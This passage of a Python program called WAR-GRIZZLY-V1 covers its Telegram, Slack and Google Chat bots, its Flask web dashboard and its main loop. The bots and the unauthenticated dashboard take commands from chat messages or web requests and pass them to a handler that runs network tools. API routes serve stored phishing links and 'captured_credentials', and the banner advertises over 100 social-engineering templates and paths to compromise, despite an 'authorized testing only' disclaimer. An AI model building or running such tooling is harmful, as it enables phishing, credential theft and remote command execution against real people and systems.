            logger.error("Telethon not installed")
            return False
        
        if not self.config.get('api_id') or not self.config.get('api_hash'):
            logger.error("Telegram API credentials not configured")
            return False
        
        try:
            self.client = TelegramClient('war_grizzly_session',
                                         self.config['api_id'],
                                         self.config['api_hash'])
            
            @self.client.on(events.NewMessage)
            async def message_handler(event):
                if event.message.text and event.message.text.startswith('/'):
                    cmd = event.message.text[1:].strip()
                    result = self.handler.execute_command(cmd, f"telegram/{event.sender_id}")
                    
                    output = result.get('output', '')
                    if len(output) > 4000:
                        output = output[:3900] + "\n... (truncated)"
                    
                    await event.reply(f"```{output}```\n*Time: {result.get('execution_time', 0):.2f}s*",
                                     parse_mode='markdown')
            
            await self.client.start(bot_token=self.config.get('bot_token'))
            logger.info("Telegram bot connected")
            self.running = True
            await self.client.run_until_disconnected()
            return True
            
        except Exception as e:
            logger.error(f"Failed to start Telegram bot: {e}")
            return False
    
    def start_bot_thread(self):
        """Start Telegram bot in background thread"""
        if self.config.get('enabled'):
            thread = threading.Thread(target=self._run_bot, daemon=True)
            thread.start()
            logger.info("Telegram bot started in background thread")
            return True
        return False
    
    def _run_bot(self):
        """Run Telegram bot in thread"""
        try:
            asyncio.run(self.start())
        except Exception as e:
            logger.error(f"Telegram bot error: {e}")

# =====================
# SLACK BOT
# =====================
class SlackBot:
    """Slack bot integration"""
    
    def __init__(self, handler: CommandHandler, db: DatabaseManager):
        self.handler = handler
        self.db = db
        self.client = None
        self.socket_client = None
        self.running = False
        self.config = {}
    
    def load_config(self):
        """Load Slack configuration"""
        config_file = os.path.join(CONFIG_DIR, "slack.json")
        try:
            if os.path.exists(config_file):
                with open(config_file, 'r') as f:
                    self.config = json.load(f)
        except Exception as e:
            logger.error(f"Failed to load Slack config: {e}")
    
    def save_config(self, bot_token: str, app_token: str = None):
        """Save Slack configuration"""
        self.config = {
            "bot_token": bot_token,
            "app_token": app_token,
            "enabled": True
        }
        config_file = os.path.join(CONFIG_DIR, "slack.json")
        try:
            with open(config_file, 'w') as f:
                json.dump(self.config, f, indent=4)
            return True
        except Exception as e:
            logger.error(f"Failed to save Slack config: {e}")
            return False
    
    def start(self):
        """Start Slack bot"""
        if not SLACK_AVAILABLE:
            logger.error("Slack SDK not installed")
            return False
        
        if not self.config.get('bot_token'):
            logger.error("Slack bot token not configured")
            return False
        
        try:
            self.client = WebClient(token=self.config['bot_token'])
            
            if self.config.get('app_token'):
                self.socket_client = SocketModeClient(
                    app_token=self.config['app_token'],
                    web_client=self.client
                )
                
                @self.socket_client.socket_mode_request_listeners.append
                def process_events(client, req: SocketModeRequest):
                    if req.type == "events_api":
                        event = req.payload.get("event", {})
                        if event.get("type") == "message" and event.get("text", "").startswith('!'):
                            cmd = event["text"][1:].strip()
                            result = self.handler.execute_command(cmd, f"slack/{event.get('user', 'unknown')}")
                            
                            self.client.chat_postMessage(
                                channel=event["channel"],
                                text=f"```{result.get('output', '')[:2000]}```\n*Time: {result.get('execution_time', 0):.2f}s*"
                            )
                
                self.socket_client.connect()
                logger.info("Slack bot connected (Socket Mode)")
                self.running = True
                
                while self.running:
                    time.sleep(1)
            else:
                logger.warning("Slack app token not provided. Limited functionality.")
                
            return True
            
        except Exception as e:
            logger.error(f"Failed to start Slack bot: {e}")
            return False
    
    def start_bot_thread(self):
        """Start Slack bot in background thread"""
        if self.config.get('enabled'):
            thread = threading.Thread(target=self.start, daemon=True)
            thread.start()
            logger.info("Slack bot started in background thread")
            return True
        return False

# =====================
# GOOGLE CHAT BOT
# =====================
class GoogleChatBot:
    """Google Chat bot integration"""
    
    def __init__(self, handler: CommandHandler, db: DatabaseManager):
        self.handler = handler
        self.db = db
        self.running = False
        self.config = {}
    
    def load_config(self):
        """Load Google Chat configuration"""
        config_file = os.path.join(CONFIG_DIR, "google_chat.json")
        try:
            if os.path.exists(config_file):
                with open(config_file, 'r') as f:
                    self.config = json.load(f)
        except Exception as e:
            logger.error(f"Failed to load Google Chat config: {e}")
    
    def save_config(self, credentials_file: str, project_id: str):
        """Save Google Chat configuration"""
        self.config = {
            "credentials_file": credentials_file,
            "project_id": project_id,
            "enabled": True
        }
        config_file = os.path.join(CONFIG_DIR, "google_chat.json")
        try:
            with open(config_file, 'w') as f:
                json.dump(self.config, f, indent=4)
            return True
        except Exception as e:
            logger.error(f"Failed to save Google Chat config: {e}")
            return False
    
    def start(self):
        """Start Google Chat bot"""
        if not GOOGLE_CHAT_AVAILABLE:
            logger.error("Google API client not installed")
            return False
        
        if not self.config.get('credentials_file'):
            logger.error("Google Chat credentials not configured")
            return False
        
        try:
            # Note: Full Google Chat integration requires webhook setup
            # This is a placeholder for the bot logic
            logger.info("Google Chat bot initialized")
            self.running = True
            return True
            
        except Exception as e:
            logger.error(f"Failed to start Google Chat bot: {e}")
            return False
    
    def start_bot_thread(self):
        """Start Google Chat bot in background thread"""
        if self.config.get('enabled'):
            thread = threading.Thread(target=self.start, daemon=True)
            thread.start()
            logger.info("Google Chat bot started in background thread")
            return True
        return False

# =====================
# WEB DASHBOARD
# =====================
class WebDashboard:
    """Web dashboard for WAR-GRIZZLY-V1"""
    
    def __init__(self, handler: CommandHandler, db: DatabaseManager):
        self.handler = handler
        self.db = db
        self.app = None
        self.socketio = None
        self.running = False
        self.port = 5000
    
    def create_app(self):
        """Create Flask application"""
        if not WEB_AVAILABLE:
            logger.error("Flask not installed")
            return None
        
        self.app = Flask(__name__)
        self.app.secret_key = secrets.token_hex(32)
        CORS(self.app)
        self.socketio = SocketIO(self.app, cors_allowed_origins="*")
        
        @self.app.route('/')
        def index():
            return self._render_dashboard()
        
        @self.app.route('/api/status')
        def api_status():
            stats = self.db.get_statistics()
            return jsonify({
                'success': True,
                'version': VERSION,
                'statistics': stats
            })
        
        @self.app.route('/api/command', methods=['POST'])
        def api_command():
            data = request.json
            if not data or 'command' not in data:
                return jsonify({'success': False, 'error': 'No command provided'})
            
            result = self.handler.execute_command(data['command'], 'web')
            return jsonify(result)
        
        @self.app.route('/api/threats')
        def api_threats():
            limit = request.args.get('limit', 20, type=int)
            threats = self.db.get_threats(limit)
            return jsonify({'success': True, 'threats': threats})
        
        @self.app.route('/api/scans')
        def api_scans():
            self.db.cursor.execute('SELECT * FROM scan_results ORDER BY timestamp DESC LIMIT 20')
            scans = [dict(row) for row in self.db.cursor.fetchall()]
            return jsonify({'success': True, 'scans': scans})
        
        @self.app.route('/api/phishing/links')
        def api_phishing_links():
            self.db.cursor.execute('SELECT * FROM phishing_links ORDER BY created_at DESC LIMIT 20')
            links = [dict(row) for row in self.db.cursor.fetchall()]
            return jsonify({'success': True, 'links': links})
        
        @self.app.route('/api/phishing/credentials')
        def api_phishing_creds():
            self.db.cursor.execute('SELECT * FROM captured_credentials ORDER BY timestamp DESC LIMIT 50')
            creds = [dict(row) for row in self.db.cursor.fetchall()]
            return jsonify({'success': True, 'credentials': creds})
        
        @self.app.route('/api/reports')
        def api_reports():
            self.db.cursor.execute('SELECT * FROM reports ORDER BY timestamp DESC LIMIT 20')
            reports = [dict(row) for row in self.db.cursor.fetchall()]
            return jsonify({'success': True, 'reports': reports})
        
        return self.app
    
    def _render_dashboard(self):
        """Render dashboard HTML"""
        return """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>🐻 WAR-GRIZZLY-V1 Dashboard</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: 'Segoe UI', Arial, sans-serif;
            background: #0a0a0f;
            color: #e0e0e0;
            min-height: 100vh;
        }
        .header {
            background: linear-gradient(135deg, #8B0000 0%, #1a1a2e 100%);
            padding: 20px 30px;
            display: flex;
            justify-content: space-between;
            align-items: center;
            border-bottom: 2px solid #e94560;
        }
        .header h1 { font-size: 28px; color: #fff; }
        .header .status { display: flex; align-items: center; gap: 10px; }
        .status-dot { width: 12px; height: 12px; border-radius: 50%; background: #00b894; animation: pulse 2s infinite; }
        @keyframes pulse { 0%, 100% { opacity: 1; } 50% { opacity: 0.5; } }
        .container { padding: 20px; max-width: 1400px; margin: 0 auto; }
        .stats-grid {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(200px, 1fr));
            gap: 20px;
            margin-bottom: 30px;
        }
        .stat-card {
            background: #16213e;
            border-radius: 10px;
            padding: 20px;
            border-left: 4px solid #e94560;
        }
        .stat-card h3 { color: #888; font-size: 12px; text-transform: uppercase; margin-bottom: 10px; }
        .stat-card .value { font-size: 32px; font-weight: bold; color: #e94560; }
        .panel {
            background: #16213e;
            border-radius: 10px;
            padding: 20px;
            margin-bottom: 20px;
        }
        .panel h2 { color: #e94560; margin-bottom: 15px; border-bottom: 1px solid #333; padding-bottom: 10px; }
        .command-input {
            display: flex;
            gap: 10px;
        }
        .command-input input {
            flex: 1;
            padding: 15px;
            background: #0a0a0f;
            border: 1px solid #333;
            border-radius: 8px;
            color: #fff;
            font-size: 16px;
        }
        .command-input button {
            padding: 15px 30px;
            background: #e94560;
            color: #fff;
            border: none;
            border-radius: 8px;
            cursor: pointer;
            font-weight: bold;
        }
        .command-input button:hover { background: #c73e54; }
        .output {
            background: #0a0a0f;
            border-radius: 8px;
            padding: 15px;
            margin-top: 15px;
            font-family: 'Courier New', monospace;
            white-space: pre-wrap;
            max-height: 400px;
            overflow-y: auto;
            border: 1px solid #333;
        }
        .tabs { display: flex; gap: 10px; margin-bottom: 20px; }
        .tab {
            padding: 10px 20px;
            background: #16213e;
            border: none;
            border-radius: 8px;
            color: #888;
            cursor: pointer;
        }
        .tab.active { background: #e94560; color: #fff; }
        table { width: 100%; border-collapse: collapse; }
        th, td { padding: 12px; text-align: left; border-bottom: 1px solid #333; }
        th { color: #e94560; font-size: 12px; text-transform: uppercase; }
        .badge {
            padding: 4px 10px;
            border-radius: 4px;
            font-size: 11px;
            font-weight: bold;
        }
        .badge-high { background: #e94560; }
        .badge-medium { background: #fdcb6e; color: #000; }
        .badge-low { background: #00b894; }
        .badge-open { background: #00b894; }
        .badge-closed { background: #d63031; }
        .footer {
            text-align: center;
            padding: 20px;
            color: #666;
            font-size: 12px;
        }
    </style>
</head>
<body>
    <div class="header">
        <h1>🐻 WAR-GRIZZLY-V1</h1>
        <div class="status">
            <span class="status-dot"></span>
            <span>System Online</span>
        </div>
    </div>
    
    <div class="container">
        <div class="stats-grid" id="stats">
            <div class="stat-card">
                <h3>Commands</h3>
                <div class="value" id="stat-commands">0</div>
            </div>
            <div class="stat-card">
                <h3>Scans</h3>
                <div class="value" id="stat-scans">0</div>
            </div>
            <div class="stat-card">
                <h3>Threats</h3>
                <div class="value" id="stat-threats">0</div>
            </div>
            <div class="stat-card">
                <h3>Phishing Links</h3>
                <div class="value" id="stat-phishing">0</div>
            </div>
            <div class="stat-card">
                <h3>Credentials</h3>
                <div class="value" id="stat-creds">0</div>
            </div>
            <div class="stat-card">
                <h3>Reports</h3>
                <div class="value" id="stat-reports">0</div>
            </div>
        </div>
        
        <div class="panel">
            <h2>🔧 Command Console</h2>
            <div class="command-input">
                <input type="text" id="command" placeholder="Enter command (type 'help' for commands)..." 
                       onkeypress="if(event.key==='Enter') runCommand()">
                <button onclick="runCommand()">Execute</button>
            </div>
            <div class="output" id="output">Welcome to WAR-GRIZZLY-V1 Dashboard
Type 'help' to see available commands.</div>
        </div>
        
        <div class="panel">
            <h2>⚠️ Recent Threats</h2>
            <div id="threats-table">
                <table>
                    <thead><tr><th>Time</th><th>Type</th><th>Source</th><th>Severity</th></tr></thead>
                    <tbody id="threats-body"><tr><td colspan="4">Loading...</td></tr></tbody>
                </table>
            </div>
        </div>
    </div>
    
    <div class="footer">
        WAR-GRIZZLY-V1 v1.0.0 | For Authorized Security Testing Only
    </div>
    
    <script>
        async function runCommand() {
            const input = document.getElementById('command');
            const output = document.getElementById('output');
            const command = input.value.trim();
            
            if (!command) return;
            
            output.textContent += '\\n\\n> ' + command + '\\n';
            input.value = '';
            
            try {
                const response = await fetch('/api/command', {
                    method: 'POST',
                    headers: {'Content-Type': 'application/json'},
                    body: JSON.stringify({command: command})
                });
                
                const data = await response.json();
                output.textContent += data.output || data.error || 'No output';
                output.scrollTop = output.scrollHeight;
            } catch (error) {
                output.textContent += 'Error: ' + error.message;
            }
        }
        
        async function loadStats() {
            try {
                const response = await fetch('/api/status');
                const data = await response.json();
                const stats = data.statistics;
                
                document.getElementById('stat-commands').textContent = stats.total_commands || 0;
                document.getElementById('stat-scans').textContent = stats.total_scans || 0;
                document.getElementById('stat-threats').textContent = stats.total_threats || 0;
                document.getElementById('stat-phishing').textContent = stats.phishing_links || 0;
                document.getElementById('stat-creds').textContent = stats.captured_credentials || 0;
                document.getElementById('stat-reports').textContent = stats.reports_generated || 0;
            } catch (error) {
                console.error('Failed to load stats:', error);
            }
        }
        
        async function loadThreats() {
            try {
                const response = await fetch('/api/threats?limit=10');
                const data = await response.json();
                const tbody = document.getElementById('threats-body');
                
                if (!data.threats || data.threats.length === 0) {
                    tbody.innerHTML = '<tr><td colspan="4">No threats detected</td></tr>';
                    return;
                }
                
                tbody.innerHTML = data.threats.map(t => `
                    <tr>
                        <td>${(t.timestamp || '').substring(0, 19)}</td>
                        <td>${t.threat_type || 'unknown'}</td>
                        <td>${t.source_ip || 'unknown'}</td>
                        <td><span class="badge badge-${t.severity || 'low'}">${t.severity || 'unknown'}</span></td>
                    </tr>
                `).join('');
            } catch (error) {
                console.error('Failed to load threats:', error);
            }
        }
        
        // Load data on page load
        loadStats();
        loadThreats();
        
        // Refresh every 30 seconds
        setInterval(loadStats, 30000);
        setInterval(loadThreats, 30000);
    </script>
</body>
</html>
"""
    
    def start(self, port: int = 5000):
        """Start web dashboard"""
        if not WEB_AVAILABLE:
            logger.error("Flask not installed. Install with: pip install flask flask-socketio flask-cors")
            return False
        
        self.port = port
        
        if not self.app:
            self.create_app()
        
        if not self.app:
            return False
        
        try:
            thread = threading.Thread(
                target=lambda: self.socketio.run(self.app, host='0.0.0.0', port=port, allow_unsafe_werkzeug=True),
                daemon=True
            )
            thread.start()
            self.running = True
            logger.info(f"Web dashboard started at http://0.0.0.0:{port}")
            return True
        except Exception as e:
            logger.error(f"Failed to start web dashboard: {e}")
            return False
    
    def start_dashboard_thread(self):
        """Start dashboard in background thread"""
        return self.start()

# =====================
# MAIN APPLICATION
# =====================
class WarGrizzlyV1:
    """Main application class"""
    
    def __init__(self):
        self.db = DatabaseManager()
        self.threat_engine = ThreatDetectionEngine(self.db)
        self.path_analyzer = NetworkPathAnalyzer(self.db)
        self.port_scanner = PortScanner(self.db)
        self.phishing_engine = PhishingEngine(self.db)
        self.report_gen = ReportGenerator(self.db)
        self.handler = CommandHandler(
            self.db, self.threat_engine, self.path_analyzer,
            self.port_scanner, self.phishing_engine, self.report_gen
        )
        
        self.discord_bot = DiscordBot(self.handler, self.db)
        self.telegram_bot = TelegramBot(self.handler, self.db)
        self.slack_bot = SlackBot(self.handler, self.db)
        self.google_chat_bot = GoogleChatBot(self.handler, self.db)
        self.web_dashboard = WebDashboard(self.handler, self.db)
        
        self.running = True
    
    def print_banner(self):
        """Print banner"""
        banner = f"""
{Colors.BOLD}{Colors.RED}╔══════════════════════════════════════════════════════════════════════════════╗
║{Colors.RESET}{Colors.WHITE}                                                                              {Colors.RED}║
║{Colors.RESET}{Colors.WHITE}  ██╗    ██╗ █████╗ ██████╗       ██████╗ ██████╗ ██╗███████╗███████╗██╗     ██╗ {Colors.RED}║
║{Colors.RESET}{Colors.WHITE}  ██║    ██║██╔══██╗██╔══██╗     ██╔════╝ ██╔══██╗██║╚══███╔╝╚══███╔╝██║     ██║ {Colors.RED}║
║{Colors.RESET}{Colors.WHITE}  ██║ █╗ ██║███████║██████╔╝     ██║  ███╗██████╔╝██║  ███╔╝   ███╔╝ ██║     ██║ {Colors.RED}║
║{Colors.RESET}{Colors.WHITE}  ██║███╗██║██╔══██║██╔══██╗     ██║   ██║██╔══██╗██║ ███╔╝   ███╔╝  ██║     ██║ {Colors.RED}║
║{Colors.RESET}{Colors.WHITE}  ╚███╔███╔╝██║  ██║██║  ██║     ╚██████╔╝██║  ██║██║███████╗███████╗███████╗██║ {Colors.RED}║
║{Colors.RESET}{Colors.WHITE}   ╚══╝╚══╝ ╚═╝  ╚═╝╚═╝  ╚═╝      ╚═════╝ ╚═╝  ╚═╝╚═╝╚══════╝╚══════╝╚══════╝╚═╝ {Colors.RED}║
║{Colors.RESET}{Colors.WHITE}                                                                              {Colors.RED}║
║{Colors.RESET}{Colors.YELLOW}                    WAR-GRIZZLY-V1 - Cyber Command Platform                   {Colors.RED}║
║{Colors.RESET}{Colors.YELLOW}                         Version: {VERSION}                                           {Colors.RED}║
╠══════════════════════════════════════════════════════════════════════════════╣
║{Colors.RESET}{Colors.CYAN}  🎯 THREAT DETECTION: DoS, DDoS, DOXX, Port Scan, Brute Force, Malware    {Colors.RED}║
║{Colors.RESET}{Colors.CYAN}  🌐 NETWORK TOOLS:    Ping, Traceroute, Nmap, Curl, Netcat, Netsh, SSH  {Colors.RED}║
║{Colors.RESET}{Colors.CYAN}  🎣 PHISHING:         100+ Social Engineering Templates                    {Colors.RED}║
║{Colors.RESET}{Colors.CYAN}  📍 PATH ANALYSIS:    Shortest Path to Compromise                          {Colors.RED}║
║{Colors.RESET}{Colors.CYAN}  🔍 SCANNING:         Port Scanning & Service Detection                    {Colors.RED}║
║{Colors.RESET}{Colors.CYAN}  🤖 BOTS:             Discord, Telegram, Slack, Google Chat, Web           {Colors.RED}║
║{Colors.RESET}{Colors.CYAN}  📊 REPORTING:        Automated Security Reports                           {Colors.RED}║
╠══════════════════════════════════════════════════════════════════════════════╣
║{Colors.RESET}{Colors.RED}  ⚠️  FOR AUTHORIZED SECURITY TESTING ONLY                                   {Colors.RED}║
╚══════════════════════════════════════════════════════════════════════════════╝{Colors.RESET}

{Colors.YELLOW}💡 Type 'help' for commands | 'status' for system status | 'exit' to quit{Colors.RESET}
"""
        print(banner)
    
    def setup_platforms(self):
        """Setup bot platforms"""
        print(f"\n{Colors.CYAN}🤖 Bot Platform Setup{Colors.RESET}")
        print(f"{Colors.CYAN}{'='*50}{Colors.RESET}")
        
        # Discord setup
        print(f"\n{Colors.RED}📱 Discord Bot{Colors.RESET}")
        discord_token = input(f"{Colors.YELLOW}Enter Discord bot token (or Enter to skip): {Colors.RESET}").strip()
        if discord_token:
            prefix = input(f"{Colors.YELLOW}Enter command prefix (default: !): {Colors.RESET}").strip() or "!"
            self.discord_bot.save_config(discord_token, prefix)
            if self.discord_bot.start_bot_thread():
                print(f"{Colors.GREEN}✅ Discord bot started!{Colors.RESET}")
        else:
            self.db.update_platform_status('discord', False, 'disabled')
        
        # Telegram setup
        print(f"\n{Colors.RED}📱 Telegram Bot{Colors.RESET}")
        api_id = input(f"{Colors.YELLOW}Enter Telegram API ID (or Enter to skip): {Colors.RESET}").strip()
        if api_id:
            api_hash = input(f"{Colors.YELLOW}Enter Telegram API Hash: {Colors.RESET}").strip()
            bot_token = input(f"{Colors.YELLOW}Enter Telegram Bot Token (optional): {Colors.RESET}").strip()
            self.telegram_bot.save_config(api_id, api_hash, bot_token or None)
            if self.telegram_bot.start_bot_thread():
                print(f"{Colors.GREEN}✅ Telegram bot started!{Colors.RESET}")
        else:
            self.db.update_platform_status('telegram', False, 'disabled')
        
        # Slack setup
        print(f"\n{Colors.RED}📱 Slack Bot{Colors.RESET}")
        slack_token = input(f"{Colors.YELLOW}Enter Slack Bot Token (or Enter to skip): {Colors.RESET}").strip()
        if slack_token:
            app_token = input(f"{Colors.YELLOW}Enter Slack App Token (optional): {Colors.RESET}").strip()
            self.slack_bot.save_config(slack_token, app_token or None)
            if self.slack_bot.start_bot_thread():
                print(f"{Colors.GREEN}✅ Slack bot started!{Colors.RESET}")
        else:
            self.db.update_platform_status('slack', False, 'disabled')
        
        # Google Chat setup
        print(f"\n{Colors.RED}📱 Google Chat Bot{Colors.RESET}")
        google_creds = input(f"{Colors.YELLOW}Enter Google credentials file path (or Enter to skip): {Colors.RESET}").strip()
        if google_creds:
            project_id = input(f"{Colors.YELLOW}Enter Google Cloud project ID: {Colors.RESET}").strip()
            self.google_chat_bot.save_config(google_creds, project_id)
            if self.google_chat_bot.start_bot_thread():
                print(f"{Colors.GREEN}✅ Google Chat bot started!{Colors.RESET}")
        else:
            self.db.update_platform_status('google_chat', False, 'disabled')
        
        # Web dashboard
        print(f"\n{Colors.RED}🌐 Web Dashboard{Colors.RESET}")
        web_enable = input(f"{Colors.YELLOW}Enable web dashboard? (y/n): {Colors.RESET}").strip().lower()
        if web_enable == 'y':
            port = input(f"{Colors.YELLOW}Enter port (default: 5000): {Colors.RESET}").strip()
            port = int(port) if port.isdigit() else 5000
            if self.web_dashboard.start(port):
                print(f"{Colors.GREEN}✅ Web dashboard at http://localhost:{port}{Colors.RESET}")
                webbrowser.open(f"http://localhost:{port}")
        
        print(f"\n{Colors.GREEN}✅ Platform setup complete!{Colors.RESET}")
    
    def run(self):
        """Main application loop"""
        os.system('cls' if os.name == 'nt' else 'clear')
        self.print_banner()
        
        # Load bot configurations
        self.discord_bot.load_config()
        self.telegram_bot.load_config()
        self.slack_bot.load_config()
        self.google_chat_bot.load_config()
        
        # Setup if first run
        if not os.path.exists(os.path.join(CONFIG_DIR, "discord.json")):
            self.setup_platforms()
        else:
            # Start bots if configured
            if self.discord_bot.config.get('enabled'):
                self.discord_bot.start_bot_thread()
            if self.telegram_bot.config.get('enabled'):
                self.telegram_bot.start_bot_thread()
            if self.slack_bot.config.get('enabled'):
                self.slack_bot.start_bot_thread()
            if self.google_chat_bot.config.get('enabled'):
                self.google_chat_bot.start_bot_thread()
            
            # Ask about web dashboard
            web_enable = input(f"{Colors.YELLOW}Enable web dashboard? (y/n): {Colors.RESET}").strip().lower()
            if web_enable == 'y':
                port = input(f"{Colors.YELLOW}Enter port (default: 5000): {Colors.RESET}").strip()
                port = int(port) if port.isdigit() else 5000
                self.web_dashboard.start(port)
                print(f"{Colors.GREEN}✅ Web dashboard at http://localhost:{port}{Colors.RESET}")
        
        print(f"\n{Colors.GREEN}✅ WAR-GRIZZLY-V1 ready! Bots are running in background.{Colors.RESET}")
        print(f"{Colors.CYAN}📊 Database: {DATABASE_FILE}{Colors.RESET}")
        print(f"{Colors.CYAN}📁 Reports: {REPORTS_DIR}{Colors.RESET}")
        print(f"\n{Colors.BOLD}Type 'help' for commands | 'exit' to quit{Colors.RESET}\n")
        
        while self.running:
            try:
                prompt = f"{Colors.RED}🐻{Colors.RESET} "
                command = input(prompt).strip()
                
                if not command:
                    continue
                
                if command.lower() == 'exit':
                    self.running = False
                    print(f"{Colors.YELLOW}👋 Shutting down WAR-GRIZZLY-V1...{Colors.RESET}")
                    break
                
                elif command.lower() == 'clear':
                    os.system('cls' if os.name == 'nt' else 'clear')
                    self.print_banner()
                    continue
                
                result = self.handler.execute_command(command)
                
                if result.get('success'):
                    output = result.get('output', '')
                    if isinstance(output, dict):
                        output = json.dumps(output, indent=2)
                    
                    print(output)
                    if result.get('execution_time'):
                        print(f"\n{Colors.GREEN}✅ Executed in {result['execution_time']:.2f}s{Colors.RESET}")
                else:
                    print(f"{Colors.RED}❌ Error: {result.get('output', 'Unknown error')}{Colors.RESET}")
                
            except KeyboardInterrupt:
                print(f"\n{Colors.YELLOW}👋 Exiting...{Colors.RESET}")
                self.running = False
            except Exception as e:
                print(f"{Colors.RED}❌ Error: {e}{Colors.RESET}")
                logger.error(f"Command error: {e}")
        
        # Cleanup
        self.phishing_engine.stop_server()
        self.db.close()
        
        print(f"\n{Colors.GREEN}✅ Shutdown complete.{Colors.RESET}")

# =====================
# MAIN ENTRY POINT
# =====================
def main():
    """Main entry point"""
    try:
        if sys.version_info < (3, 7):
            print(f"{Colors.RED}❌ Python 3.7 or higher required{Colors.RESET}")
            sys.exit(1)
        
        # Check for root privileges for advanced features
        if platform.system().lower() == 'linux' and os.geteuid() != 0:
            print(f"{Colors.YELLOW}⚠️  Warning: Running without root privileges{Colors.RESET}")
            print(f"{Colors.YELLOW}   Some features may require root{Colors.RESET}")
            print(f"{Colors.YELLOW}   Run with sudo for full functionality{Colors.RESET}")
            time.sleep(2)
        
        app = WarGrizzlyV1()
        app.run()
        
    except KeyboardInterrupt:
        print(f"\n{Colors.YELLOW}👋 Goodbye!{Colors.RESET}")
    except Exception as e:
        print(f"\n{Colors.RED}❌ Fatal error: {e}{Colors.RESET}")
        import traceback
        traceback.print_exc()
        sys.exit(1)

if __name__ == "__main__":
    main()
